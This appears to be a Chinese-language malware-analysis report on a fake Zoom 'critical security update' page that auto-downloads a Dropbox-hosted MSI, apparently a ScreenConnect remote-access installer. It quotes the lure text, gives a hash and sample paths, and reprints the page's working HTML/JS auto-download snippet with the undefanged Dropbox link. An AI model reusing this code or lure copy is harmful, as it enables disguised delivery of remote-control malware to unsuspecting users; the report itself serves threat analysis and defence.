# [sample] WebLure_FakeZoomDropboxMSI_873011c1（2026-07 仿冒 Zoom 6.5.1 强制安全更新拦截页 2 秒自动从 Dropbox 直链拉取 MSI 安装包实样）

* **攻击类型**：其他用户行为诱骗 · 仿冒软件关键安全更新强制拦截与云盘托管 MSI 投递（假冒视频会议版本过期告警 + 2 秒定时自动下载 + 滥用合法 Dropbox 直链托管安装包）
* **活跃时间与地区**：2026-07-08 首次捕获（MalwareBazaar 来源池，原始交付文件名 `zoom-update.html`） · 面向全球视频会议受众；原档案未披露具体受害地区、感染量与涉案金额
* **涉事软件与样本**：
  * **伪装平台与交付文件**：仿冒 `Zoom` 视频会议安全更新拦截页 `zoom-update.html`（页面标题 `Zoom - Update Required`，声称需升级 `Version 6.5.1`，体积 `5,424` 字节）
  * **恶意家族**：`FakeZoom-DropboxMSI`（关联同类母事件：`[事件] 假冒 Zoom 与 Meet 会议界面弹出网络故障更新倒计时静默植入监控木马.md`）
  * **托管载荷与直链（已去活）**：滥用合法云盘 `Dropbox` 分享直链 `hxxps://www[.]dropbox[.]com/scl/fi/a0hp9g4w2ddkb3ggnkivx/Zoomupdateinstaller[.]msi?rlkey=rxs41my7pahnx0bfpha0zskyi&st=69oirdr0&dl=1` 投递 `Zoomupdateinstaller.msi`（HTML 源码注释标明指向 ScreenConnect MSI）
  * **SHA-256**：`873011c181d00709fdf66f32bb3cca0c5ff3147d00ef818fef72987a6773ea66`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/FakeZoom-DropboxMSI_873011c181d0_873011c181d00709fdf66f32bb3cca0c5ff3147d00ef818fef72987a6773ea66.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/FakeZoom-DropboxMSI_873011c181d00709.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：会议链接引流进入高仿 Zoom 强制更新拦截页

* **行为序列与强迫交互**：
  1. 受害者通过钓鱼邮件或会议邀请链接访问 `zoom-update.html`，页面采用 Zoom 标志性蓝白卡片布局（主按钮与高亮色 `#0E71EB`）并居中渲染居中警告图标 `⚠️` 与更新提示框，页面内不含任何密码输入框或账号登录表单。
  2. 页面文案以“当前 Zoom 版本过旧、不再支持安全连接，必须先安装关键安全更新才能加入会议”制造参会紧迫感，并声称 `Version 6.5.1` 包含重要安全补丁与性能改进，诱导用户点击「Update Zoom Now」。
* **真实诱骗原话 / 界面文案**：

> **【高仿 Zoom 更新拦截页面主体文案（`zoom-update.html` 实测）】**
> * `"Zoom - Update Required"`（英语，网页 `<title>`：“Zoom – 需要更新”）
> * `"Zoom Update Required"`（英语，页面主标题：“Zoom 需要更新”）
> * `"Your current version of Zoom is out of date and no longer supports secure connections. A critical security update must be installed before you can join meetings."`（英语：“您当前的 Zoom 版本已过时，不再支持安全连接。必须先安装关键安全更新，然后才能加入会议。”）
> * `"Version 6.5.1 includes important security patches and performance improvements."`（英语：“版本 6.5.1 包含重要的安全补丁和性能改进。”）
> * `"Update Zoom Now"`（英语，蓝色下载按钮：“立即更新 Zoom”）
> * `"© 2026 Zoom Video Communications, Inc. All rights reserved. This is a required security update for all Zoom users."`（英语，页脚版权声明：“© 2026 Zoom Video Communications, Inc. 保留所有权利。这是面向所有 Zoom 用户的必需安全更新。”）

#### 阶段 2：加载 2 秒自动隐藏按钮、渲染假进度条并直连 Dropbox 拉取 MSI

* **行为序列与强迫交互**：
  1. 即使受害者尚未点击「Update Zoom Now」，页面在 `window.addEventListener('load', ...)` 中注册的 `2,000` 毫秒定时器也会自动触发：隐藏下载按钮 `#downloadBtn`，显示进度条区域 `#progressDiv`（CSS 动画 `@keyframes progress` 在 3 秒内由 `0%` 推进至 `100%`）。
  2. 脚本同步通过 `window.location.href` 跳转至托管在合法 `Dropbox` 的 `?dl=1` 强制下载直链，自动将 `Zoomupdateinstaller.msi` 下载至本地浏览器默认下载目录。
* **真实诱骗原话 / 界面文案**：

> **【自动下载进度条与安装引导文案（`zoom-update.html` 实测）】**
> * `"Downloading security update..."`（英语：“正在下载安全更新……”）
> * `"After downloading, run ZoomUpdateInstaller.msi to complete the update."`（英语：“下载完成后，请运行 ZoomUpdateInstaller.msi 以完成更新。”）

#### 阶段 3：诱导受害者手动运行 MSI 安装包与静态分析边界

* **行为序列与强迫交互**：
  1. 进度条下方提示受害者在下载完成后双击运行 `ZoomUpdateInstaller.msi`，引导用户绕过浏览器下载警示并确认 Windows Installer / UAC 安装流程。
  2. 静态边界：本地 `5,424` 字节实样仅包含前端 HTML/CSS/JS 诱骗与重定向跳转逻辑，未内嵌目标 MSI 二进制本体（源码注释 `<!-- DOWNLOAD BUTTON - Dropbox Link to ScreenConnect MSI -->` 标明远端 MSI 指向 ScreenConnect 远控安装程序，具体安装包哈希与安装后驻留行为须获取远端 `.msi` 后方能进一步验证）。
* **真实诱骗原话 / 界面文案**：原文未披露安装启动后的系统弹窗或二阶段交互话术。

---

### 真实样本静态逆向与代码对抗特征

* **合法云盘直链免杀与 2 秒定时自动触发**：
  * 将恶意载荷托管于高信誉合法云存储服务 `www.dropbox.com`（`?dl=1` 直链下载参数），规避基于新注册域名或恶意下载站点的 URL 黑名单拦截；同时以 `2000ms` 加载定时器和 CSS 假进度条消除用户犹豫并强化“正在进行官方更新”的心理暗示：
  ```html
  <!-- DOWNLOAD BUTTON - Dropbox Link to ScreenConnect MSI -->
  <a href="https://www.dropbox.com/scl/fi/a0hp9g4w2ddkb3ggnkivx/Zoomupdateinstaller.msi?rlkey=rxs41my7pahnx0bfpha0zskyi&st=69oirdr0&dl=1"
     class="update-btn" id="downloadBtn" onclick="startDownload()">
      Update Zoom Now
  </a>
  <script>
      // Auto-download starts after 2 seconds
      window.addEventListener('load', function() {
          setTimeout(function() {
              document.getElementById('downloadBtn').style.display = 'none';
              document.getElementById('progressDiv').style.display = 'block';
              window.location.href = 'https://www.dropbox.com/scl/fi/a0hp9g4w2ddkb3ggnkivx/Zoomupdateinstaller.msi?rlkey=rxs41my7pahnx0bfpha0zskyi&st=69oirdr0&dl=1';
          }, 2000);
      });
  </script>
  ```
* **HTML 视觉占位细节**：
  * 页面内嵌自绘 `<svg class="zoom-logo">`（填充色 `#2D8CFF`）实际路径为一简化笑脸图标，而非常规 Zoom 摄像机官方徽标，配合内联纯 CSS 卡片结构使单文件体积压缩至 `5,424` 字节且零外部静态图片依赖，便于快速批量复制与分发。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇为基于原档案与本地 HTML 实样的单包静态逆向档案；同类攻击事件脉络见 `[事件] 假冒 Zoom 与 Meet 会议界面弹出网络故障更新倒计时静默植入监控木马.md`）
* **真实下载样本**：
  * 本地样本总库原始归档（SHA-256：`873011c181d00709fdf66f32bb3cca0c5ff3147d00ef818fef72987a6773ea66`）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/FakeZoom-DropboxMSI_873011c181d0_873011c181d00709fdf66f32bb3cca0c5ff3147d00ef818fef72987a6773ea66.zip`
  * 本地样本总库解包载荷：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/FakeZoom-DropboxMSI_873011c181d00709.html`
